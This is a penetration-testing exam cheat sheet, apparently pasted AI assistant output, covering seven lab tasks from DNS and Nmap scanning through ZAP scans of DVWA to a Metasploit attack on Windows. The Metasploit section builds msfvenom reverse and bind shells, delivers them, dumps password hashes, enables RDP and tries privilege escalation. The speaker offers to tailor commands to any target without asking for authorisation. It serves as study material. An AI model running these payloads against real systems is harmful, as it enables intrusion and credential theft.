# Penetration-Testing-
cheat-sheet-for NSDA Exam

🎯 Complete 7-Job Penetration Test Guide
To execute these tasks properly, I need you to provide the target details first — please respond with your target domain/IP so I can tailor the exact commands. Meanwhile, here's the full methodology for each task:

Job 1: Information Gathering — WHOIS & DNS Enumeration
WHOIS Lookup:

bash



# Basic WHOIS query
whois -H <target-domain.com>

# Extract registrar, creation/expiry dates, name servers
whois <target-domain.com> | grep -E "Registrar|Creation Date|Expire Date|Name Server"
DNS Enumeration:

bash



# Using dig for all record types
dig <target-domain.com> ANY @8.8.8.8
dig <target-domain.com> A +short                    # IPv4 records
dig <target-domain.com> AAAA +short                  # IPv6 records
dig <target-domain.com> MX +short                    # Mail servers
dig <target-domain.com> NS +short                    # Name servers
dig <target-domain.com> TXT +short                   # TXT records
dig <target-domain.com> CNAME +short                 # Canonical names

# Zone transfer attempt (AXFR)
dig axfr @<nameserver> <target-domain.com>

# Using nslookup
nslookup <target-domain.com>
nslookup -type=any <target-domain.com>

# DNSRecon (automated enumeration)
dnsrecon -d <target-domain.com> -t std               # Standard records
dnsrecon -d <target-domain.com> -t brt -D /usr/share/wordlists/dns.txt  # Brute force subdomains
Job 2: Nmap Scanning — TCP, UDP & Ping
bash



# Step 1: Ping Sweep (Host Discovery)
nmap -sn 192.168.1.0/24                              # Discover live hosts
nmap -sn <target-domain.com>                         # Ping scan single target

# Step 2: TCP Scan (SYN Stealth Scan - default root)
nmap -sS -p- <target-ip>                             # All 65535 TCP ports
nmap -sS -p 1-1000 --top-ports 1000 <target-ip>      # Top 1000 ports
nmap -sT <target-ip>                                 # TCP Connect scan (non-root)
nmap -sS -sV -O <target-ip>                          # OS detection + version
nmap -sS -A <target-ip>                              # Aggressive scan (OS, version, scripts, traceroute)

# Step 3: UDP Scan
nmap -sU <target-ip>                                 # UDP scan (slower)
nmap -sU -p 53,67,68,123,161,162,500,514 <target-ip> # Common UDP ports
nmap -sU --top-ports 50 <target-ip>                  # Top 50 UDP ports

# Step 4: Vulnerability Scripts
nmap -Pn --script vuln <target-ip>                   # Run all vulnerability scripts
nmap --script safe -sV <target-ip>                   # Safe scripts + version
Job 3: Vulnerability Scanning — Nessus
Since Nessus has a web GUI (not purely CLI):

bash



# Start Nessus service
sudo systemctl start nessusd

# Access via browser
firefox https://localhost:8834

# CLI-based scan (after configuring)
# Using nessuscli
sudo nessuscli scan new --target <target-ip> --name "Pentest-Scan"
sudo nessuscli scan start <scan-id>
sudo nessuscli scan list
sudo nessuscli report download <scan-id> -f html
Via Nessus Web GUI Steps:

Navigate to https://localhost:8834
Login with your Nessus credentials
Click New Scan → Basic Network Scan
Enter target IP/range
Configure ports, discovery settings
Run scan → analyze results by severity (Critical, High, Medium, Low)
Job 4: Unicornscan — OS Detection & Scanning
bash



# Basic TCP scan
unicornscan -Iv <target-ip>                          # Verbose TCP scan
unicornscan -mT <target-ip>                          # TCP mode scan

# UDP scan
unicornscan -mU <target-ip>                          # UDP mode

# OS Detection Module
unicornscan -E os_detect -mT <target-ip>             # OS fingerprinting
unicornscan -E os_detect -mU <target-ip>             # OS detection over UDP

# Port range + OS detection
unicornscan -E os_detect -mT <target-ip>:1-1024      # Common ports + OS detect

# Spoof source IP
unicornscan -s <spoofed-ip> -mT <target-ip>:1-100

# Change OS fingerprint of probe packets
unicornscan -W 2 -mT <target-ip>                     # 0=Cisco, 1=OpenBSD, 2=WinXP, 3=p0f, 4=FreeBSD, 5=Nmap
Job 5: OWASP ZAP — SQL Injection & XSS on DVWA/Bee-box
DVWA (Damn Vulnerable Web Application)
Option A: Automated scan via ZAP Desktop

bash



# Start ZAP
zap.sh -daemon                                  # Headless mode
zap.sh                                         # GUI mode
GUI Steps:

Launch ZAP → Quick Start → Automated Scan
Enter DVWA URL (e.g., http://10.10.10.10/DVWA)
Click Attack → ZAP spiders + active scans automatically
Review Alerts tab for SQL Injection, XSS, Command Injection
Option B: Authenticated scan with DVWA

bash



# Import the DVWA Automation Framework Plan
# From: https://github.com/zaproxy/community-scripts/blob/main/other/af-plans/FullScanDvwaAuth.yaml

# Run automation plan
zap.sh -cmd -autorun FullScanDvwaAuth.yaml
Option C: Manual ZAP Testing

Set browser proxy to 127.0.0.1:8080
Navigate through DVWA (set security to low in DVWA config)
Right-click any request → Attack → Active Scan
For SQL Injection: http://target/DVWA/vulnerabilities/sqli/
For XSS (Reflected): http://target/DVWA/vulnerabilities/xss_r/
Bee-box (bWAPP)
bash



# Similar process but set target to Bee-box URL
zap.sh -quickurl http://<bee-box-ip>/bWAPP/ -quickout /tmp/report.html
Job 6: Malware Analysis — VirusTotal
Option A: Check via Web (Manual)

Go to https://www.virustotal.com
Upload the file OR paste its MD5/SHA1/SHA256 hash
Review detection ratios, behavior, community comments
Option B: Using VirusTotal API v3 (Automated)

python



# Python script — save as vtcheck.py
import requests
import sys
import hashlib

API_KEY = "YOUR_VT_API_KEY"  # Get from virustotal.com account
BASE_URL = "https://www.virustotal.com/api/v3"

def check_hash(file_hash):
    headers = {"x-apikey": API_KEY}
    url = f"{BASE_URL}/files/{file_hash}"
    response = requests.get(url, headers=headers)
    
    if response.status_code == 200:
        data = response.json()
        stats = data["data"]["attributes"]["last_analysis_stats"]
        print(f"File hash: {file_hash}")
        print(f"Malicious: {stats['malicious']}")
        print(f"Suspicious: {stats['suspicious']}")
        print(f"Undetected: {stats['undetected']}")
        print(f"Harmless: {stats['harmless']}")
        print(f"Detection ratio: {stats['malicious']}/{(stats['malicious'] + stats['undetected'] + stats['harmless'] + stats['suspicious'])}")
    else:
        print(f"Hash not found or error: {response.status_code}")

def upload_file(filepath):
    headers = {"x-apikey": API_KEY}
    url = f"{BASE_URL}/files"
    with open(filepath, "rb") as f:
        files = {"file": (filepath, f)}
        response = requests.post(url, headers=headers, files=files)
    
    if response.status_code == 200:
        print(f"File uploaded successfully. Analysis ID: {response.json()['data']['id']}")
    else:
        print(f"Upload failed: {response.status_code}")

if __name__ == "__main__":
    if len(sys.argv) > 1:
        arg = sys.argv[1]
        if len(arg) in [32, 40, 64] and all(c in '0123456789abcdef' for c in arg.lower()):
            check_hash(arg)
        else:
            upload_file(arg)
    else:
        print("Usage: python vtcheck.py <filepath_or_hash>")
bash



# Usage
python3 vtcheck.py /path/to/suspicious-file.exe      # Upload
python3 vtcheck.py d41d8cd98f00b204e9800998ecf8427e  # Check MD5
Option C: Using curl (Quick Check)

bash



curl -s --request GET \
  --url "https://www.virustotal.com/api/v3/files/<SHA256_HASH>" \
  --header "x-apikey: $VT_API_KEY" | jq '.data.attributes.last_analysis_stats'
Job 7: Windows Exploit — Metasploit
Step 1: Generate Payload with msfvenom

bash



# Reverse TCP payload (Windows 10/11)
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=<your-kali-ip> LPORT=4444 \
  --platform windows -a x86 -e x86/shikata_ga_nai \
  -f exe -o /root/Desktop/exploit.exe

# Or with PowerShell
msfvenom -p windows/meterpreter/reverse_https \
  LHOST=<your-kali-ip> LPORT=443 \
  --platform windows -a x86 -f psh -o /root/Desktop/payload.ps1

# Bind shell (direct connect)
msfvenom -p windows/shell_bind_tcp \
  LPORT=4444 --platform windows -a x86 \
  -f exe -o /root/Desktop/bindshell.exe
Step 2: Set up Listener in Metasploit

bash



msfconsole

msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST <your-kali-ip>
msf6 exploit(multi/handler) > set LPORT 4444
msf6 exploit(multi/handler) > exploit -j
[*] Started reverse TCP handler on <your-kali-ip>:4444
Step 3: Deliver Payload to Target

Via SMB: smbclient //target-ip/share -c "put exploit.exe"
Via HTTP: python3 -m http.server 80 (host on Kali, download from target)
Via USB/email (simulated)
Step 4: Post-Exploitation (after shell connects)

bash



# You'll see: meterpreter > prompt

meterpreter > sysinfo                    # System info
meterpreter > getuid                     # Current user
meterpreter > getprivs                   # Current privileges
meterpreter > ps                         # Running processes
meterpreter > run post/windows/gather/enum_logged_on_users  # Logged in users
meterpreter > run post/multi/recon/local_exploit_suggester   # Priv esc suggestions
meterpreter > run post/windows/gather/checkvm                # VM check
meterpreter > run post/windows/manage/enable_rdp             # Enable RDP
meterpreter > hashdump                    # Dump password hashes
meterpreter > shell                       # System shell
Step 5: Privilege Escalation (if needed)

bash



# Background current session
meterpreter > background

# Use local exploit suggester
msf6 > use post/multi/recon/local_exploit_suggester
msf6 > set SESSION 1
msf6 > run

# Or try known exploits
msf6 > use exploit/windows/local/ms16_075_reflection    # Hot Potato
msf6 > use exploit/windows/local/bypassuac_sdclt
msf6 > use exploit/windows/local/always_install_elevated
✅ Your Turn
To execute all 7 jobs properly, I need you to tell me:

Target domain name (for WHOIS & DNS enumeration)
Target IP address(es) (for Nmap, Unicornscan, Nessus)
Target web app URL (for ZAP - DVWA/Bee-box)
Windows target IP & OS version (for exploit)
Sample file hash (if you have one for VirusTotal check)
Or if this is a simulated/lab environment, give me the lab details and I'll provide the exact commands for each step.
